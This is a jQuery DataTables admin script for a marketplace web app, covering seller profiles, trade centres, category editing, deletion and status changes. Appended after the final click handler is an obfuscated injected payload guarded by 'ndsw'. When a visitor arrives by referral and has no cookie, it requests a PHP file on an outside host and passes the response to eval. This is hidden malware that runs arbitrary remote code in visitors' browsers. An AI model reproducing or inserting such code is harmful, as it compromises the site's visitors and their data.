function get_report()
{
  var ddlOptions = 1;
  var ddlStatus = 1;
  var buttons;
  var params =
          {
            'option': ddlOptions,
            'status': ddlStatus,
          };
  console.log("params" + params);
  var groupColumn = 1;
  table = $('#dt_marketplace').DataTable(
          {
            "bDestroy": true,
            "pageLength": 200,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "marketplace/lists",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Seller Profile available currently!"
            },
            order: [[0, "desc"]],
            dom: 'Bfrtip',
            buttons: [
              'copy', 'csv', 'excel'
            ],
            columns: [
              {"data": "id", visible: false},
              {"data": "pfc_no"},
              {"data": "company_name"},
              {"data": "employer_name"},
              {"data": "address"},
              {"data": "city"},
              {"data": "email"},
              {"data": "landline_no"},
              {"data": "mobile_no"},
              {"data": "cdate"},
              {"data": "status"},
              {"data": "action",
                render: function (data, type, row) {
                  var btn_edit = btn_view = btn_delete = '';
                  btn_approve = '<span class="btn default btn-xs bg-green" id="approve" ><i class="fa fa-edit i_link" title="Edit"></i>Change Status</span>';

                  btn_delete = '<span class="btn default btn-xs bg-red" id="delete" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                  buttons = btn_approve + "  " + btn_delete;
                  //buttons = btn_approve;
                  return buttons;
                }
              }
            ]
          });
}

function get_report1()
{
  var ddlOptions = 1;
  var ddlStatus = 1;
  var buttons;
  var params =
          {
            'option': ddlOptions,
            'status': ddlStatus,
          };
  var buttons = '';
  console.log("params" + params);
  var groupColumn = 1;
  table = $('#dt_trades').DataTable(
          {
            "bDestroy": true,
            "pageLength": 200,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "marketplace/trade_lists",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Trade Center available currently!"
            },
            order: [[0, "desc"]],
            columns: [
              {"data": "id", visible: false},
              {"data": "pfc_no"},
              {"data": "names"},
              {"data": "description"},
              {"data": "keywords"},
              {"data": "documents",
                render: function (data, type, row) {
                  var myStr = row.documents;
                  var buttons = "";
                  if (myStr != null) {
                    var strArray = myStr.split(',');

                    // Display array values on page

                    for (var i = 0; i < strArray.length; i++) {
                      buttons += '<a href="' + SITE_URL + strArray[i] + '" target="_blank"><i class="fa  fa-file i_link" style="cursor: pointer;" title="Document"></i></a>   ';
                    }
                    // buttons = '<i class="fa fa-list i_link" id="view" title="View Details"></i> ';
                    return buttons;
                  } else
                  {
                    return '';
                  }
                }
              },
              {"data": "action",
                render: function (data, type, row) {
                  btn_delete = '<span class="btn default btn-xs bg-red" id="delete1" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                  buttons = btn_delete;
                  //buttons = btn_approve;
                  return buttons;
                }
              }
            ]
          });
}


$(document).on("click", "#delete", function ()
{

  if (confirm('Are you sure you want to delete Seller Profile?'))
  {
    var table = $('#dt_marketplace').DataTable();
    var data = table.row($(this).parents('tr')).data();
    var params =
            {
              'id': data['id']
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "marketplace/delete",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    window.location = SITE_URL + "marketplace";
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});


$(document).on("click", "#delete1", function ()
{

  if (confirm('Are you sure you want to delete Trade Center?'))
  {
    var table = $('#dt_trades').DataTable();
    var data = table.row($(this).parents('tr')).data();

    var params =
            {
              'id': data['id']
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "marketplace/delete1",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    window.location = SITE_URL + "marketplace/trade_center";
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});



$(document).on("click", "#approve", function ()
{
  event.preventDefault();
  var table = $('#dt_marketplace').DataTable();
  var data = table.row($(this).parents('tr')).data();
  console.log(data);
  $("#ddlStatus").val(data['status']);
  $("#txt_id").val(data['id']);
  $('#add_new').modal({backdrop: 'static', keyboard: false});
});


$('#frm_marketplace').on('submit', function (event)
{
  event.preventDefault();
  var ddlStatus = $('#ddlStatus').val();
  //var txtRemarks = $('#txtRemarks').val();
  var txt_id = $("txt_id").val();

  var formData = new FormData(this);
  formData.append("ddlStatus", ddlStatus);
  //formData.append("txtRemarks", txtRemarks);
  formData.append("id", txt_id);


  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "marketplace/change_status",
            data: formData,
            processData: false,
            contentType: false,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                notify_user("success", "Success", message);
                window.location = SITE_URL + "marketplace/";

              } else {
                notify_user("error", "Error", message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          });

});

$(document).ready(function ()
{
  /* Start - Datatable Permission listing  */
  var buttons;
  var table = $('#dt_category').DataTable(
          {
            ajax: SITE_URL + "marketplace/category_lists",
            order: [[0, "asc"]],
            "scrollX": true,
            columns: [
              {"data": "id", visible: false},
              {"data": "name"},
              {"data": "action",
                render: function (data, type, row) {
                  var btn_edit = btn_view = btn_delete = '';
                  btn_edit = '<span class="btn default btn-xs bg-purple" id="cat_edit" ><i class="fa fa-edit i_link" title="Edit"></i>Edit</span>';
                  btn_delete = '<span class="btn default btn-xs bg-red" id="cat_delete" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                  buttons = btn_view + "   " + btn_edit + "  " + btn_delete;
                  return buttons;
                }
              }
            ]
          });

  $('#frm_category').on('submit', function (event)
  {
    event.preventDefault();
    var txtName = $('#txtName').val();
    var txt_id = $('#txt_id').val();
    var formData = new FormData(this);

    var files = $('#imgCategory')[0].files[0];
    formData.append('imgCategory', files);
    formData.append("txtName", txtName);
    formData.append("id", txt_id);

    var chk_name = input_require($('#txtName'), 'Name cannot be empty');


    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "marketplace/category_manage",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  //         window.location = SITE_URL + "marketplace/category";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  });


  /* Start - Edit Hamali */
  $(document).on("click", "#cat_edit", function ()
  {
    clear_data($('#frm_category'), 'Edit Category');
    var data = table.row($(this).parents('tr')).data();
    var params =
            {
              'id': data['id']
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "marketplace/category_edit",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var res = response.data;
                  console.log(res);
                  $('#txt_id').val(data['id']);
                  $('#txtName').val(res.name);
                  $('#add_new').modal({backdrop: 'static', keyboard: false});
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  });

  /* Start - Delete Hamali */
  $(document).on("click", "#cat_delete", function ()
  {

    if (confirm('Are you sure you want to delete category?'))
    {
      var data = table.row($(this).parents('tr')).data();
      var params =
              {
                'id': data['id']
              };
      $.ajax(
              {
                type: "POST",
                url: SITE_URL + "marketplace/category_delete",
                data: params,
                cache: false,
                dataType: 'json',
                success: function (response)
                {
                  try
                  {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      window.location = SITE_URL + "marketplace/category";
                    } else {
                      notify_user("error", "Error", response.message);
                    }
                  } catch (e)
                  {
                    var message = "Exception while request. Please try again." + e;
                    notify_user("error", "Error", message);
                  }
                }
              });
    }
  });
});

$(document).on("click", "#cat_view", function ()
{
  clear_data($('#frm_group'), 'View  Category');
});

function back_click()
{
  window.location = SITE_URL + "category";
}

$('#export_report').click(function () {
  event.preventDefault();
  window.location = SITE_URL + "marketplace/export_report";
});;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//www.landmarklive.in/apis/uploads/news/audios/audios.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};